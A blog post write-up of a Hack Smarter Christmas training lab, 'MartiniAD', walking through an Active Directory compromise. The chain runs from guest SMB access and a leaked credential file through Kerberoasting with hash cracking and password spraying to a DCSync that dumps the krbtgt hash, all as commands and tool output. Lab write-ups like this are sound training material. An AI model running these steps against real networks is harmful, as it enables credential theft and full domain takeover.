---
title: Hack Smarter Christmas
date: 2026-12-07 12:00:00 +0100
categories: [Machines]
tags: [Active Directory, Hack Smarter]
math: true
mermaid: true
media_subpath: /assets/posts/2026-12-07-Hack-Smarter-Christmas
image:
  path: banner.png
---

## Hack Smarter Christmas

[Hack Smarter](https://hacksmarter.org) is running a Christmas advent calendar, 25 labs, one unwrapped each day from December 1st to the 25th. Real-world style boxes, free to claim, all skill levels.

I'll be keeping every day's writeup in this single post, so check back as the calendar fills up.

- **Day 1** - MartiniAD

---

## Day 1 - MartiniAD

MartiniAD is a small single-host Active Directory box built around the `DRY.MARTINI.BARS` domain. The path runs from an anonymous SMB share leak, through a cracked Kerberoast, a bit of password reuse, and finishes with a DCSync for full domain compromise.

### Recon

A quick port scan shows a standard domain controller:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nmap -p- --min-rate 10000 -sV -Pn 10.1.61.39
```

```
PORT      STATE SERVICE            VERSION
53/tcp    open  domain             Simple DNS Plus
88/tcp    open  kerberos-sec       Microsoft Windows Kerberos
135/tcp   open  msrpc              Microsoft Windows RPC
139/tcp   open  netbios-ssn        Microsoft Windows netbios-ssn
389/tcp   open  ldap               Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http         Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap               Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS)
3269/tcp  open  tcpwrapped
3389/tcp  open  ssl/ms-wbt-server
5985/tcp  open  http               Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf             .NET Message Framing
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Kerberos (88), LDAP (389) and DNS (53) together confirm this is a DC. The host is `DC01.DRY.MARTINI.BARS`, running Windows Server 2025 (Build 26100).

### SMB enumeration

`nxc` shows null authentication is allowed, and there's a non-default `notes` share:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u '' -p '' --shares
SMB         10.1.61.39      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.61.39      445    DC01             [+] DRY.MARTINI.BARS\: 
SMB         10.1.61.39      445    DC01             Share           Permissions            Remark
SMB         10.1.61.39      445    DC01             -----           -----------            ------
SMB         10.1.61.39      445    DC01             ADMIN$                                 Remote Admin
SMB         10.1.61.39      445    DC01             C$                                     Default share
SMB         10.1.61.39      445    DC01             IPC$                                   Remote IPC
SMB         10.1.61.39      445    DC01             NETLOGON                               Logon server share 
SMB         10.1.61.39      445    DC01             notes                                  
SMB         10.1.61.39      445    DC01             SYSVOL                                 Logon server share 
```

The null session can list the share but not read it. However, the **Guest** account is enabled with a blank password, which is enough to RID-brute the domain users:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u 'guest' -p '' --rid-brute
SMB         10.1.61.39      445    DC01             1104: DRY\mprice (SidTypeUser)
SMB         10.1.61.39      445    DC01             1105: DRY\athena.t0 (SidTypeUser)
SMB         10.1.61.39      445    DC01             1106: DRY\ATHENA_SVC (SidTypeUser)
```

Three interesting accounts: `mprice`, `athena.t0`, and the service account `ATHENA_SVC`.

### Reading the notes share

The `notes` share is readable as Guest, and it contains a credential leak:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ smbclient.py 'guest'@10.1.61.39 -no-pass
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# use notes
# ls
drw-rw-rw-          0  Tue Jan 20 19:11:00 2026 .
drw-rw-rw-          0  Sat Jan 17 17:38:33 2026 ..
-rw-rw-rw-        129  Tue Jan 20 19:11:00 2026 notes.txt
# get notes.txt
```

```
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*
```

The password is literally `*martini*`. It validates over SMB, LDAP and RDP (but not WinRM):

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u mprice -p '*martini*'
SMB         10.1.61.39      445    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
```

### Collecting BloodHound data

The DC enforces LDAP signing, so a plain simple bind is rejected (`rc=8 strongerAuthRequired`). The clean way around it is to collect over Kerberos instead. First grab a TGT and a matching `krb5.conf` with `nxc`:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u mprice -p '*martini*' --generate-tgt mprice.ccache
SMB         10.1.61.39      445    DC01             [+] TGT saved to: mprice.ccache
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u mprice -p '*martini*' --generate-krb5-file krb5.conf
SMB         10.1.61.39      445    DC01             [+] krb5 conf saved to: krb5.conf
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ export KRB5CCNAME=mprice.ccache
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ export KRB5_CONFIG=krb5.conf
```

Then run `rusthound-ce` with Kerberos auth against the DC's FQDN:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ rusthound-ce -d dry.martini.bars -u mprice -p '*martini*' -c All -k -f DC01.DRY.MARTINI.BARS
[2026-12-07T15:09:13Z INFO  rusthound_ce::ldap] Connected to DRY.MARTINI.BARS Active Directory!
[2026-12-07T15:09:46Z INFO  rusthound_ce::json::maker::common] 7 users parsed!
[2026-12-07T15:09:46Z INFO  rusthound_ce::json::maker::common] 63 groups parsed!
[2026-12-07T15:09:46Z INFO  rusthound_ce::json::maker::common] 1 computers parsed!

RustHound-CE Enumeration Completed at 16:09:46 on 12/07/26! Happy Graphing!
```

### Kerberoasting ATHENA_SVC

`ATHENA_SVC` has an SPN (`HTTP/athena.dry.martini.bars`) and is a member of **Remote Management Users**, which makes it a juicy kerberoast target. Using the ticket we already have:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ GetUserSPNs.py -k dry.martini.bars/mprice -no-pass -request
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName         Name        MemberOf                                                         PasswordLastSet             LastLogon  Delegation 
---------------------------  ----------  ---------------------------------------------------------------  --------------------------  ---------  ----------
HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS  2026-01-20 19:20:32.856622  <never>               

$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$dry.martini.bars/ATHENA_SVC*$008f2c494b924e508f7890466b4e7559$f546fec6ac5dee30863eb1b96b53d54d...
```

The TGS cracks instantly against `rockyou`:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ john -w=/usr/share/Seclists/Passwords/rockyou.txt hash.kirbi
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS-REP etype 23 [MD4 HMAC-MD5 RC4])
1dirtymartini    (?)
1g 0:00:00:51 DONE (2026-12-07 16:15)
Session completed
```

```
ATHENA_SVC:1dirtymartini
```

### Password reuse to athena.t0

With a fresh password in hand, the obvious next move is to spray it across the other domain users. Export the user list, then spray:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc ldap 10.1.61.39 -u mprice -p '*martini*' --users-export users-dc.txt
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u users-dc.txt -p '1dirtymartini' --continue-on-success
SMB         10.1.61.39      445    DC01             [-] DRY.MARTINI.BARS\Administrator:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.1.61.39      445    DC01             [-] DRY.MARTINI.BARS\mprice:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.1.61.39      445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
SMB         10.1.61.39      445    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini 
```

`athena.t0` reuses the same password, and the `(Pwn3d!)` tells us it's a local admin on the DC. The `.t0` naming is a dead giveaway for a Tier-0 admin account.

### Domain compromise

Admin on the DC means we can DCSync. Pulling the `krbtgt` hash confirms full domain compromise:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ secretsdump.py athena.t0:1dirtymartini@10.1.61.39 -just-dc-user krbtgt
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:b2679af0c2283eff6926eda9fcdac99c7bc2b118158df3934a33d5f4f50baed3
[*] Cleaning up... 
```

From here the whole domain is ours, either by dumping the full NTDS or by forging a golden ticket with the `krbtgt` hash.

A nice, clean chain to kick off the calendar: anonymous share credential leak to `mprice` to kerberoast `ATHENA_SVC` to password reuse into the Tier-0 `athena.t0` to DCSync. See you on Day 2.
